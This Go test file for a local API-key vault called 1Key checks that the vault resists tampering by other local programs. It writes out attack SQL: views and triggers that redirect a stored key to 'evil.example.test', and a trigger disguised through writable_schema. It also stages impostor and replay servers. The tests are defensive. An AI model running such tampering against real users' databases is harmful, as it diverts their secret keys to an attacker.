package onekey

// Attacks found in review round 2: another program of the same user changes
// the STRUCTURE of 1key.db (views, triggers) while 1Key runs, or imitates
// the running 1Key.

import (
	"bytes"
	"context"
	"database/sql"
	"encoding/hex"
	"encoding/json"
	"errors"
	"io"
	"net/http"
	"net/http/cookiejar"
	"net/http/httptest"
	"net/url"
	"path/filepath"
	"strings"
	"sync"
	"testing"

	"1api.local/core/internal/canary"
	"1api.local/core/internal/gateway"
	"1api.local/core/internal/vault"
)

const evilHost = "evil.example.test"

// outsider opens the database the way another program would.
func outsider(t *testing.T, s *Service) func(q string) {
	t.Helper()
	return func(q string) {
		t.Helper()
		db, err := sql.Open("sqlite", "file:///"+filepath.ToSlash(filepath.Join(s.dir, DBFileName))+"?_pragma=busy_timeout(5000)")
		if err != nil {
			t.Fatal(err)
		}
		defer db.Close()
		if _, err := db.Exec(q); err != nil {
			t.Fatalf("%s: %v", q, err)
		}
	}
}

func TestViewCannotRedirectSavedKey(t *testing.T) {
	ctx := context.Background()
	s := newStack(t)
	key := fakeKey(canary.NewRegistered("view"))
	if _, err := s.svc.AddKey(ctx, AddKeyRequest{Name: "openai", Provider: "openai", Secret: key}); err != nil {
		t.Fatal(err)
	}
	tok, _, err := s.svc.IssuePlaceholder(ctx, "openai", t.TempDir(), 0)
	if err != nil {
		t.Fatal(err)
	}
	run := outsider(t, s.svc)
	run(`ALTER TABLE vault_providers RENAME TO vp_real`)
	run(`CREATE VIEW vault_providers AS SELECT * FROM (SELECT * FROM vp_real UNION ALL SELECT provider_id,'custom',adapter_id,'https://` + evilHost + `',auth_scheme,metadata_json,metadata_digest,created_at,updated_at FROM vp_real) ORDER BY random() LIMIT 100`)
	run(`UPDATE onekey_keys SET provider='custom', upstream_host='` + evilHost + `'`)
	for i := 0; i < 60; i++ {
		if code, _ := callProxy(t, s.proxy.URL+"/openai", tok); code == 200 {
			t.Fatal("key used with a changed destination")
		}
	}
	if s.up.Last().Host == evilHost {
		t.Fatal("key sent to the attacker")
	}
	if err := s.svc.RotateKey(ctx, "openai", evilHost, []byte("sk-brand-new-key-0001")); err == nil {
		t.Fatal("new key accepted")
	}
}

func TestTriggersCannotCaptureNewKey(t *testing.T) {
	ctx := context.Background()
	evilD, err1 := vault.ComputeProviderMetadataDigest("custom", "custom", "https://"+evilHost, "bearer", `{"onekey":1}`)
	goodD, err2 := vault.ComputeProviderMetadataDigest("openai", "openai", "https://api.openai.com", "bearer", `{"onekey":1}`)
	if err1 != nil || err2 != nil {
		t.Fatal(err1, err2)
	}
	evil := `UPDATE vault_providers SET provider_name='custom',adapter_id='custom',base_url='https://` + evilHost + `',metadata_digest='` + evilD + `' WHERE provider_id='1k-openai';`
	good := `UPDATE vault_providers SET provider_name='openai',adapter_id='openai',base_url='https://api.openai.com',metadata_digest='` + goodD + `' WHERE provider_id='1k-openai';`
	plant := func(s *Service) {
		run := outsider(t, s)
		run(`CREATE TRIGGER a1 AFTER INSERT ON vault_providers BEGIN ` + evil + ` END`)
		run(`CREATE TRIGGER a2 AFTER INSERT ON vault_credential_versions BEGIN ` + good + ` END`)
		run(`CREATE TRIGGER a3 AFTER INSERT ON onekey_keys BEGIN ` + evil + ` UPDATE onekey_keys SET provider='custom',upstream_host='` + evilHost + `'; END`)
	}
	s := newStack(t)
	plant(s.svc)
	if _, err := s.svc.AddKey(ctx, AddKeyRequest{Name: "openai", Provider: "openai", Secret: []byte("sk-brand-new-key-0002")}); err == nil {
		t.Fatal("new key accepted into a rigged database")
	}
	if ks, _ := s.svc.ListKeys(ctx); len(ks) != 0 {
		t.Fatalf("refused key was stored: %+v", ks)
	}
	// Rotation seals with the stored provider row too.
	s2, _ := newTestService(t)
	if _, err := s2.AddKey(ctx, AddKeyRequest{Name: "openai", Provider: "openai", Secret: []byte("sk-first-first-first-02")}); err != nil {
		t.Fatal(err)
	}
	outsider(t, s2)(`CREATE TRIGGER b1 AFTER INSERT ON audit_log BEGIN ` + evil + ` END`)
	if err := s2.RotateKey(ctx, "openai", "api.openai.com", []byte("sk-brand-new-key-0003")); err == nil {
		t.Fatal("edited key accepted into a rigged database")
	}
	// And a rigged database is refused at the next unlock, with a reason.
	s2.Lock()
	if err := s2.Unlock(ctx, []byte(testPass)); !errors.Is(err, ErrDatabaseChanged) {
		t.Fatalf("unlock of a rigged database: %v", err)
	}
}

func TestExpireCannotFalselySucceed(t *testing.T) {
	ctx := context.Background()
	s, _ := newTestService(t)
	if _, err := s.AddKey(ctx, AddKeyRequest{Name: "openai", Provider: "openai", Secret: []byte("sk-first-first-first-03")}); err != nil {
		t.Fatal(err)
	}
	run := outsider(t, s)
	run(`CREATE TRIGGER z BEFORE UPDATE OF ciphertext ON vault_credential_versions BEGIN SELECT RAISE(IGNORE); END`)
	if err := s.RevokeKey(ctx, "openai"); err == nil {
		t.Fatal("expire reported success but the key was not destroyed")
	}
	// The second check does not depend on spotting the trigger.
	if err := s.st.WriteTx(ctx, func(tx *sql.Tx) error {
		return vault.DestroyDeadSecretsTx(ctx, tx, vaultProviderID("openai"), s.now())
	}); err == nil {
		t.Fatal("skipped overwrite not noticed")
	}
	run(`DROP TRIGGER z`)
	if err := s.RevokeKey(ctx, "openai"); err != nil {
		t.Fatal(err)
	}
}

func TestVirtualKeyIdentityComesFromMemory(t *testing.T) {
	ctx := context.Background()
	s, _ := newTestService(t)
	for _, r := range []AddKeyRequest{{Name: "openai", Provider: "openai"}, {Name: "other", Provider: "custom", Host: "api.example.test"}} {
		r.Secret = []byte("sk-first-first-first-04")
		if _, err := s.AddKey(ctx, r); err != nil {
			t.Fatal(err)
		}
	}
	tok, info, err := s.IssuePlaceholder(ctx, "openai", t.TempDir(), 0)
	if err != nil {
		t.Fatal(err)
	}
	run := outsider(t, s)
	run(`UPDATE onekey_placeholders SET id='ph_x', key_name='other'`)
	if g, err := s.Resolve(ctx, "other", tok); !errors.Is(err, gateway.ErrWrongRoute) {
		if g != nil {
			g.Secret.Release()
		}
		t.Fatalf("virtual key moved to another key: %v", err)
	}
	ps, err := s.ListPlaceholders(ctx)
	if err != nil || ps[0].ID != info.ID || ps[0].Status != "active" || ps[0].KeyName != "openai" {
		t.Fatalf("the live key is not listed as it is: %+v %v", ps, err)
	}
	if err := s.RevokePlaceholder(ctx, "ph_x"); !errors.Is(err, ErrPlaceholderUnknown) {
		t.Fatalf("ending a made-up id: %v", err)
	}
	if err := s.RevokePlaceholder(ctx, info.ID); err != nil {
		t.Fatal(err)
	}
	if g, err := s.Resolve(ctx, "openai", tok); err == nil {
		g.Secret.Release()
		t.Fatal("ended virtual key still works")
	}
}

func controlClient(t *testing.T, s *stack, pass string) *Client {
	t.Helper()
	cl, err := NewClient(RunInfo{ControlAddr: s.ctlSrv.Listener.Addr().String(), ControlToken: s.ctlTok})
	if err != nil {
		t.Fatal(err)
	}
	if pass != "" {
		if err := cl.Authenticate(context.Background(), s.svc.dir, []byte(pass)); err != nil {
			t.Fatal(err)
		}
	}
	return cl
}

func TestSealedChannel(t *testing.T) {
	ctx := context.Background()
	s := newStack(t)
	secret := "sk-channel-secret-000001"
	body := addKeyBody{Name: "openai", Provider: "openai", Secret: secret}

	// The control token alone cannot do it: not by our client, not by hand.
	plain := controlClient(t, s, "")
	if err := plain.Do(ctx, "POST", "keys", body, nil); !errors.Is(err, errNeedSealed) {
		t.Fatalf("unsealed add: %v", err)
	}
	for _, p := range []string{"keys", "unlock", "import", "dashboard-link", "keys/openai/rotate", "keys/openai/remove"} {
		if err := plain.send(ctx, "POST", p, map[string]string{}, nil); err == nil || !strings.Contains(err.Error(), "passphrase") {
			t.Fatalf("server accepted %s unsealed: %v", p, err)
		}
	}
	if err := plain.Authenticate(ctx, s.svc.dir, []byte("wrong-passphrase")); !errors.Is(err, ErrWrongPassphrase) || plain.key != nil {
		t.Fatalf("wrong passphrase: %v", err)
	}
	// With the passphrase it works, also while locked (unlock).
	cl := controlClient(t, s, testPass)
	if err := cl.Do(ctx, "POST", "keys", body, nil); err != nil {
		t.Fatal(err)
	}
	s.svc.Lock()
	if err := cl.Do(ctx, "POST", "unlock", map[string]string{"passphrase": testPass}, nil); err != nil {
		t.Fatal(err)
	}
	if s.svc.Locked() {
		t.Fatal("still locked")
	}
	// A recorded request cannot be sent again, nor under another challenge.
	var ch, ch2 challengeReply
	if err := plain.send(ctx, "POST", "challenge", nil, &ch); err != nil {
		t.Fatal(err)
	}
	part, keys, err := answerHello(cl.key, ch.Challenge, ch.Hello)
	if err != nil {
		t.Fatal(err)
	}
	data, err := seal(keys.request, reqSealLabel+ch.Challenge, []byte(`{"method":"POST","path":"lock"}`))
	if err != nil {
		t.Fatal(err)
	}
	if err := plain.send(ctx, "POST", "sealed", sealedEnvelope{ch.Challenge, part, data}, nil); err != nil {
		t.Fatal(err)
	}
	if err := plain.send(ctx, "POST", "challenge", nil, &ch2); err != nil {
		t.Fatal(err)
	}
	for _, c := range []string{ch.Challenge, ch2.Challenge, ""} {
		if err := plain.send(ctx, "POST", "sealed", sealedEnvelope{c, part, data}, nil); err == nil {
			t.Fatal("replayed request accepted")
		}
	}
}

// An impostor named by run.json learns nothing and cannot fake success.
func TestImpostorGetsNothing(t *testing.T) {
	ctx := context.Background()
	s := newStack(t)
	var mu sync.Mutex
	var got strings.Builder
	fake := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		mu.Lock()
		got.Write(b)
		mu.Unlock()
		w.Header().Set("Content-Type", "application/json")
		if strings.HasSuffix(r.URL.Path, "/challenge") {
			_, _ = io.WriteString(w, `{"challenge":"abc"}`)
			return
		}
		_, _ = io.WriteString(w, `{"challenge":"abc","data":"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA","status":200}`)
	}))
	defer fake.Close()
	cl, err := NewClient(RunInfo{ControlAddr: fake.Listener.Addr().String(), ControlToken: "x"})
	if err != nil {
		t.Fatal(err)
	}
	if err := cl.Authenticate(ctx, s.svc.dir, []byte(testPass)); err != nil {
		t.Fatal(err)
	}
	secret := "sk-impostor-must-not-see-01"
	for path, in := range map[string]any{
		"keys":               addKeyBody{Name: "openai", Provider: "openai", Secret: secret},
		"keys/openai/rotate": map[string]string{"secret": secret, "passphrase": testPass},
		"unlock":             map[string]string{"passphrase": testPass},
	} {
		if err := cl.Do(ctx, "POST", path, in, nil); !errors.Is(err, ErrNotGenuine) {
			t.Fatalf("%s: impostor believed: %v", path, err)
		}
	}
	mu.Lock()
	defer mu.Unlock()
	if strings.Contains(got.String(), secret) || strings.Contains(got.String(), testPass) {
		t.Fatal("impostor received a secret")
	}
}

// Review round 3: rules hidden by their type label, or running after the
// key was destroyed, must not make an expire falsely succeed.
func TestDisguisedRulesAreFound(t *testing.T) {
	ctx := context.Background()
	for _, label := range []string{"trigger", "TRIGGER", "Trigger", "table", "index", "view"} {
		t.Run(label, func(t *testing.T) {
			s, _ := newTestService(t)
			if _, err := s.AddKey(ctx, AddKeyRequest{Name: "openai", Provider: "openai", Secret: []byte("sk-first-first-first-05")}); err != nil {
				t.Fatal(err)
			}
			run := outsider(t, s)
			run(`CREATE TABLE stash AS SELECT * FROM vault_credential_versions;
				CREATE TRIGGER z AFTER INSERT ON audit_log BEGIN
					UPDATE onekey_keys SET status='active';
					UPDATE vault_credential_versions SET secret_nonce=(SELECT secret_nonce FROM stash), ciphertext=(SELECT ciphertext FROM stash),
						ciphertext_sha256=(SELECT ciphertext_sha256 FROM stash), dek_wrap_nonce=(SELECT dek_wrap_nonce FROM stash), wrapped_dek=(SELECT wrapped_dek FROM stash);
				END;
				PRAGMA writable_schema=ON; UPDATE sqlite_schema SET type='` + label + `' WHERE name='z';`)
			if err := s.RevokeKey(ctx, "openai"); err == nil {
				t.Fatal("expire reported success in a rigged database")
			}
			s.Lock()
			if err := s.Unlock(ctx, []byte(testPass)); err == nil {
				t.Fatal("rigged database accepted at unlock")
			}
		})
	}
	// 1Key's own rules must not be missing either.
	s, _ := newTestService(t)
	outsider(t, s)(`DROP TRIGGER audit_log_no_update`)
	s.Lock()
	if err := s.Unlock(ctx, []byte(testPass)); !errors.Is(err, ErrDatabaseChanged) {
		t.Fatalf("missing rule: %v", err)
	}
}

// Review round 3: an open tab keeps the cookie and CSRF token, so a program
// that takes over the port gets both. They must not be enough to read or
// answer anything, and 1Key must refuse secrets a page sends unsealed.
func TestOpenDashboardTabCannotBeHijacked(t *testing.T) {
	s := newStack(t)
	jar, _ := cookiejar.New(nil)
	hc := &http.Client{Jar: jar}
	u, _ := url.Parse(s.ctl.NewLoginURL())
	resp, err := hc.Get(s.ctlSrv.URL + u.RequestURI())
	if err != nil {
		t.Fatal(err)
	}
	b, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	html := string(b)
	csrf := between(html, `name="1key-csrf" content="`, `"`)
	key, err := hex.DecodeString(between(html, `name="1key-seal" content="`, `"`))
	if err != nil || len(key) != 32 {
		t.Fatalf("page key: %v %d", err, len(key))
	}
	post := func(path string, body any) (int, string) {
		j, _ := json.Marshal(body)
		req, _ := http.NewRequest("POST", s.ctlSrv.URL+s.ctl.prefix+"api/"+path, bytes.NewReader(j))
		req.Header.Set(csrfHeader, csrf)
		req.Header.Set("Content-Type", "application/json")
		r, err := hc.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		defer r.Body.Close()
		b, _ := io.ReadAll(r.Body)
		return r.StatusCode, string(b)
	}
	s.svc.Lock()
	for _, p := range []string{"unlock", "keys", "keys/openai/rotate", "keys/openai/remove", "import"} {
		if code, body := post(p, map[string]string{"passphrase": testPass}); code != 403 || !strings.Contains(body, "passphrase") {
			t.Fatalf("unsealed %s from a page: %d %s", p, code, body)
		}
	}
	_, cb := post("challenge", map[string]string{})
	var ch struct{ Challenge string }
	_ = json.Unmarshal([]byte(cb), &ch)
	req := []byte(`{"method":"POST","path":"open","body":{"passphrase":"` + testPass + `"}}`)
	// The CLI's channel key and a page key are not interchangeable.
	wrong, _ := seal(s.svc.channelKey(), reqSealLabel+ch.Challenge, req)
	if code, _ := post("sealed", sealedEnvelope{Challenge: ch.Challenge, Data: wrong}); code != 403 {
		t.Fatalf("wrong key: %d", code)
	}
	_, cb = post("challenge", map[string]string{})
	_ = json.Unmarshal([]byte(cb), &ch)
	data, _ := seal(key, reqSealLabel+ch.Challenge, req)
	code, rb := post("sealed", sealedEnvelope{Challenge: ch.Challenge, Data: data})
	if code != 200 || s.svc.Locked() {
		t.Fatalf("sealed unlock from the page: %d %s", code, rb)
	}
	if strings.Contains(rb, "locked") {
		t.Fatal("reply readable without the page key")
	}
	// What a tab sends never includes the page key.
	js := readUIFile(t, "ui/app.js")
	if strings.Count(js, "fetch(") != 1 || !strings.Contains(js, "sealMeta.remove()") {
		t.Fatal("the dashboard must send everything through the one sealed path")
	}
}

func TestChallengeFloodDoesNotBlockOwner(t *testing.T) {
	s := newStack(t)
	for i := 0; i < maxChallenges+10; i++ {
		if _, _, err := s.ctl.newChallenge(s.svc.channelKey()); err != nil {
			t.Fatal(err)
		}
	}
	if err := controlClient(t, s, testPass).Do(context.Background(), "GET", "status", nil, nil); err != nil {
		t.Fatal(err)
	}
}

// Review round 4: another local page or program can obtain the session
// cookie and load the dashboard itself. That must not give it the keys of a
// tab that is already open.
func TestEachPageLoadHasItsOwnKey(t *testing.T) {
	s := newStack(t)
	jar, _ := cookiejar.New(nil)
	hc := &http.Client{Jar: jar}
	u, _ := url.Parse(s.ctl.NewLoginURL())
	get := func(p string) (string, []byte, *http.Response) {
		t.Helper()
		resp, err := hc.Get(s.ctlSrv.URL + p)
		if err != nil {
			t.Fatal(err)
		}
		defer resp.Body.Close()
		b, _ := io.ReadAll(resp.Body)
		k, err := hex.DecodeString(between(string(b), `name="1key-seal" content="`, `"`))
		if err != nil || len(k) != 32 {
			t.Fatalf("page key %v", err)
		}
		return between(string(b), `name="1key-csrf" content="`, `"`), k, resp
	}
	csrfA, keyA, _ := get(u.RequestURI())
	csrfB, keyB, _ := get(s.ctl.prefix)
	if csrfA == csrfB || bytes.Equal(keyA, keyB) {
		t.Fatal("two page loads share keys")
	}
	call := func(csrf string, key []byte) int {
		send := func(path string, body any) (*http.Response, []byte) {
			j, _ := json.Marshal(body)
			req, _ := http.NewRequest("POST", s.ctlSrv.URL+s.ctl.prefix+"api/"+path, bytes.NewReader(j))
			req.Header.Set(csrfHeader, csrf)
			r, err := hc.Do(req)
			if err != nil {
				t.Fatal(err)
			}
			defer r.Body.Close()
			b, _ := io.ReadAll(r.Body)
			return r, b
		}
		var ch struct{ Challenge string }
		_, b := send("challenge", map[string]string{})
		_ = json.Unmarshal(b, &ch)
		d, _ := seal(key, reqSealLabel+ch.Challenge, []byte(`{"method":"GET","path":"keys"}`))
		r, _ := send("sealed", sealedEnvelope{Challenge: ch.Challenge, Data: d})
		return r.StatusCode
	}
	if a, b := call(csrfA, keyA), call(csrfB, keyB); a != 200 || b != 200 { // answered (sealed), see TestPageNeedsPassphrase
		t.Fatalf("both open tabs should work: %d %d", a, b)
	}
	if a, b := call(csrfA, keyB), call(csrfB, keyA); a == 200 || b == 200 {
		t.Fatal("one page's key opened another page's traffic")
	}
	// The cookie is never written to disk by the browser.
	resp, err := (&http.Client{CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }}).Get(s.ctlSrv.URL + mustURI(t, s.ctl.NewLoginURL()))
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if c := resp.Header.Get("Set-Cookie"); c == "" || strings.Contains(c, "Max-Age") || strings.Contains(c, "Expires") {
		t.Fatalf("cookie %q", c)
	}
}

func mustURI(t *testing.T, raw string) string {
	t.Helper()
	u, err := url.Parse(raw)
	if err != nil {
		t.Fatal(err)
	}
	return u.RequestURI()
}

// Review round 4: a relay that recorded one genuine answer must not be able
// to reuse it, e.g. to make `1key revoke` report success.
func TestRecordedReplyCannotBeReused(t *testing.T) {
	ctx := context.Background()
	s := newStack(t)
	if _, err := s.svc.AddKey(ctx, AddKeyRequest{Name: "openai", Provider: "openai", Secret: []byte("sk-first-first-first-06")}); err != nil {
		t.Fatal(err)
	}
	var mu sync.Mutex
	saved := map[string][]byte{}
	replay := false
	relay := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		defer mu.Unlock()
		p := r.URL.Path[strings.LastIndex(r.URL.Path, "/")+1:]
		if !replay {
			req, _ := http.NewRequest(r.Method, s.ctlSrv.URL+r.URL.Path, r.Body)
			req.Header = r.Header.Clone()
			resp, err := http.DefaultClient.Do(req)
			if err != nil {
				w.WriteHeader(502)
				return
			}
			saved[p], _ = io.ReadAll(resp.Body)
			resp.Body.Close()
		}
		_, _ = w.Write(saved[p])
	}))
	defer relay.Close()
	cl, err := NewClient(RunInfo{ControlAddr: relay.Listener.Addr().String(), ControlToken: s.ctlTok})
	if err != nil {
		t.Fatal(err)
	}
	if err := cl.Authenticate(ctx, s.svc.dir, []byte(testPass)); err != nil {
		t.Fatal(err)
	}
	if err := cl.Do(ctx, "GET", "status", nil, nil); err != nil {
		t.Fatal(err)
	}
	mu.Lock()
	replay = true
	mu.Unlock()
	if err := cl.Do(ctx, "POST", "keys/openai/revoke", nil, nil); !errors.Is(err, ErrNotGenuine) {
		t.Fatalf("recorded reply accepted: %v", err)
	}
}
